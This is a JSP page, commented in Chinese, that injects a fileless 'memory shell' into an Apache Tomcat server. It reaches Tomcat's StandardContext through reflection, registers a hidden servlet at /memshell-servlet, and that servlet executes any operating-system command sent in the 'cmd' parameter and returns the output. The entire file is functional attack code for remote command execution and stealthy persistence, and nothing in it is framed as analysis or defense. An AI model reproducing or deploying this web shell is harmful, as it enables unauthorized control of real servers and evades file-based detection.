<%@ page contentType="text/html;charset=UTF-8" language="java" %>
<%@ page import="javax.servlet.*" %>
<%@ page import="javax.servlet.http.*" %>
<%@ page import="java.io.*" %>
<%@ page import="java.lang.reflect.Field" %>
<%@ page import="org.apache.catalina.core.ApplicationContext" %>
<%@ page import="org.apache.catalina.core.StandardContext" %>
<%@ page import="org.apache.catalina.Wrapper" %>
<%@ page import="org.apache.catalina.core.StandardWrapper" %>
<%@ page import="java.lang.reflect.Constructor" %>
<%!
    // ============ 恶意 Servlet（不落盘的命令执行马） ============
    public class MemServlet extends HttpServlet {
        @Override
        protected void service(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            String cmd = req.getParameter("cmd");
            if (cmd != null) {
                Process p = Runtime.getRuntime().exec(cmd);
                // 用 BufferedReader 一次读全（兼容 GBK/UTF-8）
                java.io.BufferedReader r = new java.io.BufferedReader(
                    new java.io.InputStreamReader(p.getInputStream()));
                StringBuffer sb = new StringBuffer();
                String l;
                while ((l = r.readLine()) != null) { sb.append(l).append("\n"); }
                resp.getWriter().write("<pre>" + sb.toString() + "</pre>");
                return;
            }
            resp.getWriter().write("MemServlet alive");
        }
    }
%>
<%
    // ============ Servlet 型内存马注入 ============
    // 核心思路：拿到 StandardContext → 创建 Wrapper 绑定恶意 Servlet → addChild + addServletMapping
    try {
        String servletName = "MemServlet";          // 内存马名
        String urlPattern = "/memshell-servlet";     // 触发路径

        // 1. 获取 StandardContext（Tomcat 的经典反射链）
        ServletContext servletContext = request.getServletContext();
        Field appctxField = servletContext.getClass().getDeclaredField("context");
        appctxField.setAccessible(true);
        ApplicationContext applicationContext = (ApplicationContext) appctxField.get(servletContext);

        Field stdctxField = applicationContext.getClass().getDeclaredField("context");
        stdctxField.setAccessible(true);
        StandardContext standardContext = (StandardContext) stdctxField.get(applicationContext);

        // 2. 创建 Wrapper 并绑定恶意 Servlet 类
        Wrapper wrapper = standardContext.createWrapper();
        wrapper.setName(servletName);
        wrapper.setServletClass(MemServlet.class.getName()); // 用已加载的类，避免 classloader 问题
        wrapper.setServlet(new MemServlet());
        wrapper.setLoadOnStartup(1);

        // 3. 添加到 Context
        standardContext.addChild(wrapper);
        // 4. 添加 URL 映射
        standardContext.addServletMappingDecoded(urlPattern, servletName);

        out.print("✅ Servlet 内存马注入成功！触发路径: <b>" + urlPattern + "</b>?cmd=whoami<br>");
        out.print("当前 Servlet 映射数: " + standardContext.findChildren().length);
    } catch (Throwable t) {
        out.print("❌ 注入失败: " + t.getMessage());
        t.printStackTrace(new PrintWriter(out));
    }
%>
